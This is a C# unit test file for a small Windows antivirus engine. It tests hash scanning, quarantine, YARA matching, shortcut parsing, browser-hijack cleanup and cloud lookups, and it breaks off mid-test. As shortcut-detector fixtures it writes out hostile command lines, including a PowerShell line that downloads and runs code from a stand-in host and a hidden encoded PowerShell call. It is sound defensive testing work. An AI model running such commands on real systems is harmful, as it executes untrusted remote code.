using System.Security.Cryptography;
using System.Text;
using TinyAV.Core.Db;
using TinyAV.Core.Quarantine;
using TinyAV.Core.Repair;
using TinyAV.Core.Scanners;
using TinyAV.Core.Yara;

namespace TinyAV.Tests;

public class CoreTests : IDisposable
{
    private readonly string _t = Path.Combine(Path.GetTempPath(), "tinyav_" + Guid.NewGuid().ToString("N"));
    static byte[] Sha(byte[] b) { using var s = SHA256.Create(); return s.ComputeHash(b); }
    static byte[] Rnd(int n) { var b = new byte[n]; using var r = RandomNumberGenerator.Create(); r.GetBytes(b); return b; }
    public CoreTests() => Directory.CreateDirectory(_t);
    public void Dispose() { try { Directory.Delete(_t, true); } catch { } }

    [Fact]
    public void Bloom_NoFalseNegatives_AndRoundTrip()
    {
        var bf = BloomFilter.ForCapacity(1000);
        var items = Enumerable.Range(0, 1000).Select(i => Sha(BitConverter.GetBytes(i))).ToList();
        items.ForEach(h => bf.Add(h));
        var p = Path.Combine(_t, "bloom.bin"); bf.Save(p);
        var l = BloomFilter.Load(p);
        Assert.All(items, h => Assert.True(l.Contains(h)));
        int fp = Enumerable.Range(5000, 5000).Count(i => l.Contains(Sha(BitConverter.GetBytes(i))));
        Assert.True(fp < 50);
    }

    [Fact]
    public void Eicar_Scan_Quarantine_Restore()
    {
        var f = Path.Combine(_t, "eicar_test.txt");
        // Dùng payload vô hại: Defender trên máy dev sẽ chặn chuỗi EICAR thật khi ghi ra đĩa.
        File.WriteAllText(f, "TINYAV-HARMLESS-TEST-PAYLOAD");
        // HashScanner chỉ quét đuôi thực thi → đổi tên thành .com như docs
        var com = Path.Combine(_t, "eicar.com"); File.Move(f, com);
        using var db = new ThreatDb(Path.Combine(_t, "t.sqlite"));
        db.Insert(BitConverter.ToString(HashScanner.ComputeSha256(com)).Replace("-", ""), "EICAR", "test");
        var wl = new WhitelistManager(Path.Combine(_t, "wl.json"));
        var det = new HashScanner(db, wl).ScanFile(com);
        Assert.NotNull(det); Assert.Equal("EICAR", det!.Name);

        var qm = new QuarantineManager(Path.Combine(_t, "q"), wl);
        var item = qm.Quarantine(com, det.Name);
        Assert.False(File.Exists(com));
        Assert.Single(qm.List());
        qm.Restore(item.Id);
        Assert.True(File.Exists(com));
        Assert.Empty(qm.List());
        Assert.Null(new HashScanner(db, wl).ScanFile(com)); // đã whitelist hash
    }

    [Fact]
    public void Whitelist_PathWildcards()
    {
        var wl = new WhitelistManager();
        wl.Data.PathExclusions.Add(@"D:\code\**");
        var wl2 = new WhitelistManager(Path.Combine(_t, "w.json")); wl2.AddPath(@"D:\code\**");
        Assert.True(wl2.IsPathExcluded(@"D:\code\proj\bin\a.exe"));
        Assert.False(wl2.IsPathExcluded(@"D:\other\a.exe"));
    }

    [Theory]
    [InlineData("invoice.pdf.exe", true)]
    [InlineData("photo.jpg.scr", true)]
    [InlineData("setup.exe", false)]
    [InlineData("report.pdf", false)]
    public void DoubleExtension(string n, bool exp) => Assert.Equal(exp, HeuristicScanner.HasDoubleExtension(n));

    [Fact]
    public void Rlo_Detected() => Assert.True(HeuristicScanner.HasRlo("abc\u202Efdp.exe"));

    [Fact]
    public void Entropy_RandomHigh_ZeroLow()
    {
        Assert.True(PeAnalyzer.Entropy(Rnd(65536)) > 7.9);
        Assert.Equal(0, PeAnalyzer.Entropy(new byte[1000]));
    }

    [Fact]
    public void Lnk_Parser_DetectsPowerShellHidden()
    {
        var ms = new MemoryStream(); var w = new BinaryWriter(ms);
        w.Write(0x4Cu); w.Write(new byte[16]);            // size + CLSID
        w.Write(0x4u | 0x8u | 0x20u | 0x80u);            // name? no: HasRelativePath|HasArguments|IsUnicode (+HasName bit 0x4 -> include name)
        w.Write(new byte[0x4C - 24]);
        void S(string s) { w.Write((ushort)s.Length); w.Write(Encoding.Unicode.GetBytes(s)); }
        S("desc"); S(@"..\powershell.exe"); S("-w hidden -enc AAAA");
        var info = LnkParser.Parse(ms.ToArray());
        Assert.NotNull(info);
        Assert.True(LnkParser.IsMalicious(info!, out _));
    }

    [Fact]
    public void UsbRepair_Unhides_And_BacksUpAutorun()
    {
        var h = Path.Combine(_t, "secret.txt"); File.WriteAllText(h, "x"); File.SetAttributes(h, FileAttributes.Hidden | FileAttributes.System);
        File.WriteAllText(Path.Combine(_t, "autorun.inf"), "[autorun]");
        var r = UsbRepair.Repair(_t);
        Assert.Equal(1, r.Unhidden); Assert.Equal(1, r.AutorunBackedUp);
        Assert.Equal((FileAttributes)0, File.GetAttributes(h) & (FileAttributes.Hidden | FileAttributes.System));
        Assert.True(File.Exists(Path.Combine(_t, "autorun.inf.tinyav.bak")));
    }

    [Fact]
    public void Hosts_Reset_BacksUp()
    {
        var hosts = Path.Combine(_t, "hosts"); File.WriteAllText(hosts, "0.0.0.0 windowsupdate.com");
        var r = new SystemRepair(Path.Combine(_t, "bk")).ResetHosts(hosts);
        Assert.True(r.Success); Assert.DoesNotContain("windowsupdate", File.ReadAllText(hosts)); Assert.NotEmpty(Directory.GetFiles(Path.Combine(_t, "bk"), "hosts_*.bak"));
    }
}

public class YaraTests
{
    private static byte[] B(string s) => System.Text.Encoding.GetEncoding(28591).GetBytes(s);

    private const string Rules = @"
import ""pe""
rule TextAny : tag1 { meta: description = ""demo"" score = 80
  strings: $a = ""evil_payload"" nocase $b = ""other"" condition: any of them }
rule Hex1 { strings: $h = { 4D 5A ?? 00 [1-3] 50 45 } condition: $h }
rule MzAt { strings: $m = ""MZ"" condition: $m at 0 and filesize < 1KB }
rule Both { strings: $a = ""aaa"" $b = ""bbb"" condition: all of them }
rule Rx { strings: $r = /ab[0-9]{3}c/ condition: $r }
rule Uint { condition: uint16(0) == 0x5A4D and not (uint8(2) == 1) }
rule Cnt { strings: $x = ""z"" condition: #x >= 3 }
rule TwoOf { strings: $a1 = ""one"" $a2 = ""two"" $a3 = ""three"" condition: 2 of ($a*) }
rule WideS { strings: $w = ""Hi"" wide condition: $w }
rule UsesModule { condition: pe.is_dll() }
rule Fw { strings: $f = ""cat"" fullword condition: $f }
";

    [Fact]
    public void Loads_Supported_And_Skips_Modules()
    {
        var set = YaraRuleSet.LoadText(Rules);
        Assert.Equal(10, set.Loaded);
        Assert.Contains(set.Skipped, s => s.StartsWith("UsesModule"));
    }

    [Theory]
    [InlineData("xx EVIL_PAYLOAD xx", "TextAny", true)]
    [InlineData("nothing", "TextAny", false)]
    [InlineData("MZ\x90\0ab.PE", "Hex1", true)]
    [InlineData("MZ\x90\0abcdPE", "Hex1", false)]
    [InlineData("MZ-short", "MzAt", true)]
    [InlineData("xMZ", "MzAt", false)]
    [InlineData("aaa only", "Both", false)]
    [InlineData("aaa bbb", "Both", true)]
    [InlineData("zz ab123c zz", "Rx", true)]
    [InlineData("ab12c", "Rx", false)]
    [InlineData("MZ\0\0", "Uint", true)]
    [InlineData("zzz", "Cnt", true)]
    [InlineData("zz", "Cnt", false)]
    [InlineData("one three", "TwoOf", true)]
    [InlineData("one", "TwoOf", false)]
    [InlineData("H\0i\0", "WideS", true)]
    [InlineData("a cat b", "Fw", true)]
    [InlineData("concatenate", "Fw", false)]
    public void Rule_Matches(string data, string rule, bool expected)
    {
        var set = YaraRuleSet.LoadText(Rules);
        Assert.Equal(expected, set.Scan(B(data)).Any(m => m.Rule == rule));
    }

    [Fact]
    public void Meta_And_Export_RoundTrip()
    {
        var set = YaraRuleSet.LoadText(Rules);
        var m = set.Scan(B("evil_payload")).First(x => x.Rule == "TextAny");
        Assert.Equal("demo", m.Description); Assert.Equal(80, m.Score);
        var exported = set.Export(new HashSet<string> { "Cnt" });
        var again = YaraRuleSet.LoadText(exported);
        Assert.Equal(set.Loaded - 1, again.Loaded);
    }
}

public class FalsePositiveTests
{
    private static byte[] Lnk(string target, string args)
    {
        var ms = new MemoryStream(); var w = new BinaryWriter(ms);
        w.Write(0x4Cu); w.Write(new byte[16]); w.Write(0x8u | 0x20u | 0x80u); w.Write(new byte[0x4C - 24]);
        void S(string s) { w.Write((ushort)s.Length); w.Write(Encoding.Unicode.GetBytes(s)); }
        S(target); S(args); return ms.ToArray();
    }

    [Fact] public void Lnk_FlushDns_NotMalicious() => Assert.False(LnkParser.IsMalicious(LnkParser.Parse(Lnk(@"C:\Windows\System32\cmd.exe", "/c ipconfig /flushdns"))!, out _));
    [Fact] public void Lnk_CmdStartsExe_IsMalicious() => Assert.True(LnkParser.IsMalicious(LnkParser.Parse(Lnk(@"C:\Windows\System32\cmd.exe", "/c start malware.exe"))!, out _));
    [Fact] public void Lnk_PowershellDownload_IsMalicious() => Assert.True(LnkParser.IsMalicious(LnkParser.Parse(Lnk(@"powershell.exe", "-nop iex (curl http://x/y)"))!, out _));
    [Fact] public void RecentShortcut_NotDoubleExtension() => Assert.False(HeuristicScanner.HasDoubleExtension("Report.docx.LNK"));
}

public class SignatureTests
{
    [Theory]
    [InlineData(@"C:\Windows\System32\cmd.exe")]       // ký catalog
    [InlineData(@"C:\Windows\System32\notepad.exe")]
    public void WindowsBinaries_AreTrusted(string p)
    {
        if (!File.Exists(p)) return;
        var (valid, signer) = SignatureVerifier.Verify(p);
        Assert.True(valid); Assert.Contains("Microsoft", signer ?? "");
    }

    [Fact]
    public void Unsigned_File_IsInvalid()
    {
        var f = Path.GetTempFileName();
        try { File.WriteAllBytes(f, new byte[2000]); Assert.False(SignatureVerifier.Verify(f).Valid); } finally { File.Delete(f); }
    }
}

public class DbBuilderTests
{
    private static byte[] Hex(string h) { var b = new byte[32]; for (int i = 0; i < 32; i++) b[i] = Convert.ToByte(h.Substring(i * 2, 2), 16); return b; }

    [Fact]
    public void Build_FromHashFile_ProducesLookupableDb()
    {
        var dir = Path.Combine(Path.GetTempPath(), "tav_dbb_" + Guid.NewGuid().ToString("N")); Directory.CreateDirectory(dir);
        try
        {
            var h1 = new string('a', 64); var h2 = new string('b', 63) + "c";
            File.WriteAllText(Path.Combine(dir, "h.txt"), "# c\n" + h1 + "\nnot-a-hash\n" + h2.ToUpperInvariant() + "\n");
            var o = new DbBuildOptions { OutDir = Path.Combine(dir, "db"), HashFile = Path.Combine(dir, "h.txt"), Zip = true };
            DbBuilder.Build(o, _ => { });
            using var db = new ThreatDb(Path.Combine(o.OutDir, "threat_hashes.sqlite"), Path.Combine(o.OutDir, "bloom.bin"));
            Assert.NotNull(db.Lookup(Hex(h1)));
            Assert.NotNull(db.Lookup(Hex(h2)));
            Assert.Null(db.Lookup(Hex(new string('d', 64))));
            Assert.Single(Directory.GetFiles(o.OutDir, "*.zip"));
        }
        finally { Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools(); try { Directory.Delete(dir, true); } catch { } }
    }
}



public class IndicatorTests
{
    [Fact]
    public void Load_AlwaysIncludesBuiltin_EvenWithoutFile()
    {
        var ind = AdwIndicators.Load(null);
        Assert.Contains(ind.Paths, p => p.Contains("Conduit"));
        Assert.Contains(ind.BlockedSigners, s => s == "Babylon");
        Assert.False(string.IsNullOrEmpty(ind.Version));
    }

    [Fact]
    public void Load_MergesFileWithoutDuplicates()
    {
        var f = Path.GetTempFileName();
        try
        {
            File.WriteAllText(f, "{\"paths\":[\"C:\\\\X\\\\Evil\",\"%ProgramFiles%\\\\conduit\"],\"browser_extensions\":[\"abc\"]}");
            var ind = AdwIndicators.Load(f);
            Assert.Contains(@"C:\X\Evil", ind.Paths);
            Assert.Equal(1, ind.Paths.Count(p => p.Equals(@"%ProgramFiles%\Conduit", StringComparison.OrdinalIgnoreCase)));
            Assert.Contains("abc", ind.BrowserExtensions);
        }
        finally { File.Delete(f); }
    }

    [Fact]
    public void BrokenJson_FallsBackToBuiltin() 
    {
        var f = Path.GetTempFileName();
        try { File.WriteAllText(f, "{not json"); Assert.NotEmpty(AdwIndicators.Load(f).Paths); } finally { File.Delete(f); }
    }
}

public class ClamTests
{
    [Fact]
    public void ParseClamLines_SplitsSha256Md5AndWhitelist()
    {
        var d = new DbBuilder.ClamData();
        DbBuilder.ParseClamLines(new string('a', 64) + ":100:Sha.Fam\n" + new string('b', 32) + ":200:Md5.Fam\n" + new string('c', 32) + ":*:Wild\nbad:1:x", d);
        DbBuilder.ParseClamLines(new string('b', 32) + ":200:fp", d, whitelist: true);
        Assert.Single(d.Sha256); Assert.Single(d.Md5); Assert.Contains(new string('b', 32), d.Whitelist);
    }

    [Fact]
    public void Md5PlusSize_Signature_DetectsFile()
    {
        var dir = Path.Combine(Path.GetTempPath(), "tav_clam_" + Guid.NewGuid().ToString("N")); Directory.CreateDirectory(dir);
        try
        {
            var f = Path.Combine(dir, "x.exe"); File.WriteAllBytes(f, Encoding.ASCII.GetBytes("TINYAV-HARMLESS-TEST-PAYLOAD-md5"));
            var (_, md5) = HashScanner.ComputeBoth(f);
            File.WriteAllText(Path.Combine(dir, "c.hsb"), BitConverter.ToString(md5).Replace("-", "").ToLowerInvariant() + ":" + new FileInfo(f).Length + ":Test.Clam.Md5\n");
            var o = new DbBuildOptions { OutDir = Path.Combine(dir, "db"), NoBazaar = true, ClamHsb = Path.Combine(dir, "c.hsb") };
            DbBuilder.Build(o, _ => { });
            using var db = new ThreatDb(Path.Combine(o.OutDir, "threat_hashes.sqlite"), Path.Combine(o.OutDir, "bloom.bin"));
            var det = new HashScanner(db, new WhitelistManager(Path.Combine(dir, "wl.json"))).ScanFile(f);
            Assert.NotNull(det); Assert.Equal("Test.Clam.Md5", det!.Name);
        }
        finally { Microsoft.Data.Sqlite.SqliteConnection.ClearAllPools(); try { Directory.Delete(dir, true); } catch { } }
    }
}

public class YaraMergeTests
{
    [Fact]
    public void Merge_DedupesByName_AndKeepsGoodFileWhenAnotherIsBroken()
    {
        const string a = "rule R1 { strings: $a = \"abc123\" condition: $a }\nrule R2 { strings: $a = \"def456\" condition: $a }";
        const string dup = "rule R2 { strings: $a = \"zzzzzz\" condition: $a }\nrule R3 { strings: $a = \"ghi789\" condition: $a }";
        const string broken = "rule X { strings: $a = \"unterminated condition: $a }";
        var merged = DbBuilder.MergeYara(new[] { ("s1", "a.yar", a), ("s2", "b.yar", dup), ("s2", "c.yar", broken) });
        var set = TinyAV.Core.Yara.YaraRuleSet.LoadText(merged);
        Assert.Equal(new[] { "R1", "R2", "R3" }, set.RuleNames.OrderBy(x => x).ToArray());
        Assert.Contains("def456", merged); Assert.DoesNotContain("zzzzzz", merged);
    }

    [Theory]
    [InlineData("rules-master/Antidebug_AntiVM/antidebug.yar", true)]
    [InlineData("rules-master/Crypto/crypto_signatures.yar", true)]
    [InlineData("rules-master/malware/APT_X.yar", false)]
    public void NoisyPaths(string p, bool noisy) => Assert.Equal(noisy, DbBuilder.IsNoisyYaraPath(p));
}

public class CloudTests
{
    private sealed class Fake : TinyAV.Core.Cloud.ICloudProvider
    {
        public Func<string, TinyAV.Core.Cloud.CloudVerdict> F = _ => new();
        public int Calls;
        public string Name => "VirusTotal"; public TimeSpan MinInterval => TimeSpan.Zero;
        public Task<TinyAV.Core.Cloud.CloudVerdict> LookupAsync(string sha, CancellationToken ct) { Calls++; return Task.FromResult(F(sha)); }
    }

    private static (string File, string Dir) Temp()
    {
        var dir = Path.Combine(Path.GetTempPath(), "tav_cloud_" + Guid.NewGuid().ToString("N")); Directory.CreateDirectory(dir);
        var f = Path.Combine(dir, "unknown.exe"); File.WriteAllBytes(f, new byte[] { 1, 2, 3, 4, 5 });
        return (f, dir);
    }

    private static TinyAV.Core.Models.Detection Heur(string f) => new(TinyAV.Core.Models.DetectionKind.Heuristic, TinyAV.Core.Models.Severity.Suspicious, "Heuristic.RiskScore", f, "score=60");

    [Fact]
    public void Malicious_UpgradesToCritical_Clean_DropsFalsePositive_Unknown_Keeps()
    {
        var (f, dir) = Temp();
        try
        {
            var keys = new TinyAV.Core.Cloud.CloudKeys();
            var fake = new Fake();
            var v = new TinyAV.Core.Cloud.CloudVerifier(keys, dir, fake);

            fake.F = _ => new() { Source = "VirusTotal", Found = true, Malicious = 40, Total = 70, Engines = { "X:Trojan" } };
            var r = v.Refine(new[] { Heur(f) }).Single();
            Assert.Equal(TinyAV.Core.Models.Severity.Critical, r.Severity); Assert.Equal("Cloud.Malicious", r.Name);

            File.WriteAllBytes(f, new byte[] { 9, 9, 9 });  // hash mới → không dính cache
            fake.F = _ => new() { Source = "VirusTotal", Found = true, Malicious = 0, Total = 70 };
            Assert.Empty(v.Refine(new[] { Heur(f) }));

            File.WriteAllBytes(f, new byte[] { 7, 7, 7 });
            fake.F = _ => new() { Source = "VirusTotal", Found = false };
            var kept = v.Refine(new[] { Heur(f) }).Single();
            Assert.Equal("Heuristic.RiskScore", kept.Name); Assert.Contains("chưa có dữ liệu", kept.Detail);
        }
        finally { try { Directory.Delete(dir, true); } catch { } }
    }

    [Fact]
    public void NeverTouchesHashOrYaraDetections_AndDoesNotCallCloud()
    {
        var (f, dir) = Temp();
        try
        {
            var fake = new Fake(); var v = new TinyAV.Core.Cloud.CloudVerifier(new TinyAV.Core.Cloud.CloudKeys(), dir, fake);
            fake.F = _ => new() { Source = "VirusTotal", Found = true, Malicious = 0, Total = 70 };
            var input = new[] { new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Hash, TinyAV.Core.Models.Severity.Critical, "Malware.X", f), new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Yara, TinyAV.Core.Models.Severity.Warning, "YARA.R", f) };
            Assert.Equal(2, v.Refine(input).Count); Assert.Equal(0, fake.Calls);
        }
        finally { try { Directory.Delete(dir, true); } catch { } }
    }

    [Fact]
    public void Respects_PerScanLimit_And_Caches()
    {
        var (f, dir) = Temp();
        try
        {
            var keys = new TinyAV.Core.Cloud.CloudKeys { MaxLookupsPerScan = 1 };
            var fake = new Fake { F = _ => new() { Source = "VirusTotal", Found = true, Malicious = 0, Total = 70 } };
            var v = new TinyAV.Core.Cloud.CloudVerifier(keys, dir, fake);
            Assert.NotNull(v.Lookup(new string('a', 64))); Assert.NotNull(v.Lookup(new string('a', 64)));  // lần 2 từ cache
            Assert.Null(v.Lookup(new string('b', 64)));                                                   // vượt hạn mức
            Assert.Equal(1, fake.Calls);
        }
        finally { try { Directory.Delete(dir, true); } catch { } }
    }

    [Fact]
    public void Keys_RoundTrip_EncryptedOnDisk()
    {
        var dir = Path.Combine(Path.GetTempPath(), "tav_keys_" + Guid.NewGuid().ToString("N")); Directory.CreateDirectory(dir);
        try
        {
            new TinyAV.Core.Cloud.CloudKeys { VirusTotal = "SECRET-KEY-123", Provider = "VirusTotal" }.Save(dir);
            Assert.DoesNotContain("SECRET-KEY-123", File.ReadAllText(Path.Combine(dir, "cloud.dat"), Encoding.GetEncoding(28591)));
            Assert.Equal("SECRET-KEY-123", TinyAV.Core.Cloud.CloudKeys.Load(dir).VirusTotal);
        }
        finally { try { Directory.Delete(dir, true); } catch { } }
    }

    [Fact] public void NoKey_Disabled() => Assert.False(new TinyAV.Core.Cloud.CloudVerifier(new TinyAV.Core.Cloud.CloudKeys(), Path.GetTempPath()).Enabled);
}

public class FallbackAndRemediationTests
{
    [Fact]
    public void Amsi_ResultThreshold_And_Extensions()
    {
        Assert.False(AmsiScanner.IsDetectedResult(0));
        Assert.False(AmsiScanner.IsDetectedResult(32767));
        Assert.True(AmsiScanner.IsDetectedResult(32768));
        Assert.True(AmsiScanner.IsDetectedResult(40000));

        Assert.True(AmsiScanner.ShouldScan("evil.ps1"));
        Assert.True(AmsiScanner.ShouldScan("app.exe"));
        Assert.False(AmsiScanner.ShouldScan("readme.txt"));
    }

    [Fact]
    public void Amsi_SafeOnMissingAndExcludedFiles()
    {
        var wl = new WhitelistManager();
        wl.AddPath(@"C:\safe\**");
        using var amsi = new AmsiScanner(wl);
        Assert.Null(amsi.ScanFile(@"C:\nonexistent_file_12345.ps1"));
        Assert.Null(amsi.ScanFile(@"C:\safe\script.ps1"));
    }

    [Fact]
    public void Remediator_Handles_Task_Policy_And_Extension()
    {
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Suspicious, "Persistence.Task.UserDir", @"C:\Windows\System32\Tasks\BadTask")));
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Browser, TinyAV.Core.Models.Severity.Suspicious, "Browser.ForcedPolicy", @"HKCU\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist")));
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Browser, TinyAV.Core.Models.Severity.Warning, "PUP.BrowserExtension", @"C:\ext\badid")));
    }

    [Fact]
    public void Remediator_MovesBrowserExtension_ToBackup()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_rem_" + Guid.NewGuid().ToString("N"));
        var extDir = Path.Combine(root, "ext_bad");
        var bkDir = Path.Combine(root, "backup");
        Directory.CreateDirectory(extDir);
        File.WriteAllText(Path.Combine(extDir, "manifest.json"), "{}");
        try
        {
            var rem = new Remediator(bkDir);
            var res = rem.Fix(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Browser, TinyAV.Core.Models.Severity.Warning, "PUP.BrowserExtension", extDir));
            Assert.True(res.Success);
            Assert.False(Directory.Exists(extDir));
            Assert.Single(Directory.GetDirectories(bkDir, "ext_*"));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void DevToolPaths_AreRecognized()
    {
        Assert.True(WhitelistManager.IsKnownDevToolPath(@"C:\Program Files\Git\usr\bin\bash.exe"));
        Assert.True(WhitelistManager.IsKnownDevToolPath(@"C:\Users\dev\AppData\Local\ms-playwright\chromium-1140\chrome-win\chrome.exe"));
        Assert.True(WhitelistManager.IsKnownDevToolPath(@"C:\Program Files\WindowsApps\App\app.exe"));
        Assert.False(WhitelistManager.IsKnownDevToolPath(@"C:\Users\dev\Downloads\payload.exe"));
    }

    [Fact]
    public void ArchiveScanner_Detects_Hash_And_DoubleExt_InZip()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_zip_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        var dbPath = Path.Combine(root, "threat.sqlite");
        var zipPath = Path.Combine(root, "bundle.zip");
        try
        {
            var payload = Encoding.UTF8.GetBytes("harmless-archive-test-payload-12345");
            string hex;
            using (var sha = System.Security.Cryptography.SHA256.Create())
                hex = BitConverter.ToString(sha.ComputeHash(payload)).Replace("-", "").ToLowerInvariant();

            using var db = new TinyAV.Core.Db.ThreatDb(dbPath);
            db.InsertMany(new[] { (hex, (string?)"Test.ArchiveMalware", (string?)"Test") });

            using (var z = System.IO.Compression.ZipFile.Open(zipPath, System.IO.Compression.ZipArchiveMode.Create))
            {
                var e1 = z.CreateEntry("sub/evil.exe");
                using (var s = e1.Open()) s.Write(payload, 0, payload.Length);

                var e2 = z.CreateEntry("invoice.pdf.exe");
                using (var s = e2.Open()) s.Write(new byte[] { 1, 2, 3 }, 0, 3);
            }

            var wl = new WhitelistManager();
            var arch = new ArchiveScanner(new HashScanner(db, wl), wl);
            var hits = arch.ScanZip(zipPath).ToList();

            Assert.Contains(hits, d => d.Name == "Test.ArchiveMalware" && d.Target == zipPath && (d.Detail?.Contains("sub/evil.exe") ?? false));
            Assert.Contains(hits, d => d.Name == "Heuristic.DoubleExtension" && d.Target == zipPath);
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void BrowserScanner_And_Remediator_CleanHijackedPreferences()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_pref_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        var pref = Path.Combine(root, "Preferences");
        var bkDir = Path.Combine(root, "backup");
        File.WriteAllText(pref, """
        {
          "homepage": "https://search.conduit.com/?q=1",
          "homepage_is_newtabpage": false,
          "session": { "startup_urls": ["https://google.com", "https://trovi.com/"] },
          "default_search_provider_data": { "template_url_data": { "url": "https://search.babylon.com/?q={searchTerms}" } }
        }
        """);
        try
        {
            var bs = new BrowserScanner(AdwIndicators.Load(null));
            var d = bs.CheckPreferencesFile(pref, "Chrome (Default)");
            Assert.NotNull(d);
            Assert.Equal("Browser.HijackedPref", d!.Name);
            Assert.True(Remediator.CanHandle(d));
            Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Suspicious, "Persistence.Service.UnsignedUserDir", @"HKLM\SYSTEM\CurrentControlSet\Services\BadSvc")));

            var rr = new Remediator(bkDir).Fix(d);
            Assert.True(rr.Success);
            Assert.Null(bs.CheckPreferencesFile(pref, "Chrome (Default)"));
            Assert.Contains("https://google.com", File.ReadAllText(pref));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void BrowserScanner_ReadsExtensionName_And_HandlesSideloadReg()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_ext_" + Guid.NewGuid().ToString("N"));
        var id = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
        var verDir = Path.Combine(root, "Default", "Extensions", id, "1.0.0_0");
        var locDir = Path.Combine(verDir, "_locales", "en");
        Directory.CreateDirectory(locDir);
        File.WriteAllText(Path.Combine(verDir, "manifest.json"), """{ "name": "__MSG_appName__", "version": "1.0" }""");
        File.WriteAllText(Path.Combine(locDir, "messages.json"), """{ "appName": { "message": "Shady Free VPN" } }""");
        try
        {
            var ind = AdwIndicators.Load(null);
            ind.BrowserExtensions.Add(id);
            var bs = new BrowserScanner(ind);
            var hits = bs.ScanUserDataDir(root, "Chrome").ToList();
            Assert.Single(hits);
            Assert.Equal("PUP.BrowserExtension", hits[0].Name);
            Assert.Contains("Shady Free VPN", hits[0].Detail);
            Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Browser, TinyAV.Core.Models.Severity.Warning, "PUP.BrowserExtension.Reg", $@"HKCU\Software\Google\Chrome\Extensions\{id}")));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void BrowserScanner_Detects_RiskyThirdPartyExt_And_FirefoxHijack()
    {
        var root = Path.Combine(Path.GetTempPath(), "tav_ff_" + Guid.NewGuid().ToString("N"));
        var extDir = Path.Combine(root, "chrome", "Default", "Extensions", "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", "1.0_0");
        var ffProf = Path.Combine(root, "ff", "abc.default");
        var bkDir = Path.Combine(root, "bk");
        Directory.CreateDirectory(extDir);
        Directory.CreateDirectory(ffProf);
        File.WriteAllText(Path.Combine(extDir, "manifest.json"),
            """{ "name": "WeirdUpdater", "update_url": "https://evil-cdn.example/update.xml", "permissions": ["cookies", "<all_urls>"] }""");
        var prefsJs = Path.Combine(ffProf, "prefs.js");
        File.WriteAllText(prefsJs, "user_pref(\"browser.startup.homepage\", \"https://trovi.com/\");\nuser_pref(\"browser.theme\", \"dark\");\n");
        try
        {
            var bs = new BrowserScanner(AdwIndicators.Load(null));
            var cHits = bs.ScanUserDataDir(Path.Combine(root, "chrome"), "Chrome").ToList();
            Assert.Contains(cHits, d => d.Name == "Browser.RiskyThirdPartyExt" && (d.Detail?.Contains("WeirdUpdater") ?? false));

            var fHits = bs.ScanFirefoxProfiles(Path.Combine(root, "ff")).ToList();
            Assert.Single(fHits);
            Assert.Equal("Browser.FirefoxHijackedPref", fHits[0].Name);

            var rr = new Remediator(bkDir).Fix(fHits[0]);
            Assert.True(rr.Success);
            Assert.Empty(bs.ScanFirefoxProfiles(Path.Combine(root, "ff")));
            Assert.Contains("browser.theme", File.ReadAllText(prefsJs));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void ThreatDb_Md5BloomFilter_And_ArchiveExtensions()
    {
        Assert.True(ArchiveScanner.IsArchive("a.zip"));
        Assert.True(ArchiveScanner.IsArchive("a.7z"));
        Assert.True(ArchiveScanner.IsArchive("a.rar"));
        Assert.True(ArchiveScanner.IsArchive("a.tar.gz"));
        Assert.False(ArchiveScanner.IsArchive("a.txt"));

        var root = Path.Combine(Path.GetTempPath(), "tav_md5b_" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(root);
        try
        {
            var payload = Encoding.UTF8.GetBytes("md5-bloom-test-payload");
            byte[] md5;
            using (var m = System.Security.Cryptography.MD5.Create()) md5 = m.ComputeHash(payload);
            var md5Hex = BitConverter.ToString(md5).Replace("-", "").ToLowerInvariant();

            var dbPath = Path.Combine(root, "threat.sqlite");
            var bloomShaPath = Path.Combine(root, "bloom.bin");
            var bloomMd5Path = Path.Combine(root, "bloom_md5.bin");

            var bf = TinyAV.Core.Db.BloomFilter.ForCapacity(1);
            bf.Add(md5);
            bf.Save(bloomMd5Path);

            using (var db = new TinyAV.Core.Db.ThreatDb(dbPath))
                db.InsertMd5Many(new[] { (md5Hex, (long)payload.Length, (string?)"Test.Md5Bloom", (string?)"ClamAV") });

            using var dbWithBloom = new TinyAV.Core.Db.ThreatDb(dbPath, bloomShaPath, bloomMd5Path);
            var hit = dbWithBloom.LookupMd5(md5, payload.Length);
            Assert.NotNull(hit);
            Assert.Equal("Test.Md5Bloom", hit!.Family);
            Assert.Null(dbWithBloom.LookupMd5(new byte[16], 123));
        }
        finally { try { Directory.Delete(root, true); } catch { } }
    }

    [Fact]
    public void Remediator_Handles_Ifeo_AppInit_And_ShellExt()
    {
        Assert.True(Remediator.CanHandle(new TinyAV.Core.Models.Detection(TinyAV.Core.Models.DetectionKind.Persistence, TinyAV.Core.Models.Severity.Critical, "Persistence.IFEO.Debugger", @"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe\Debugger")));
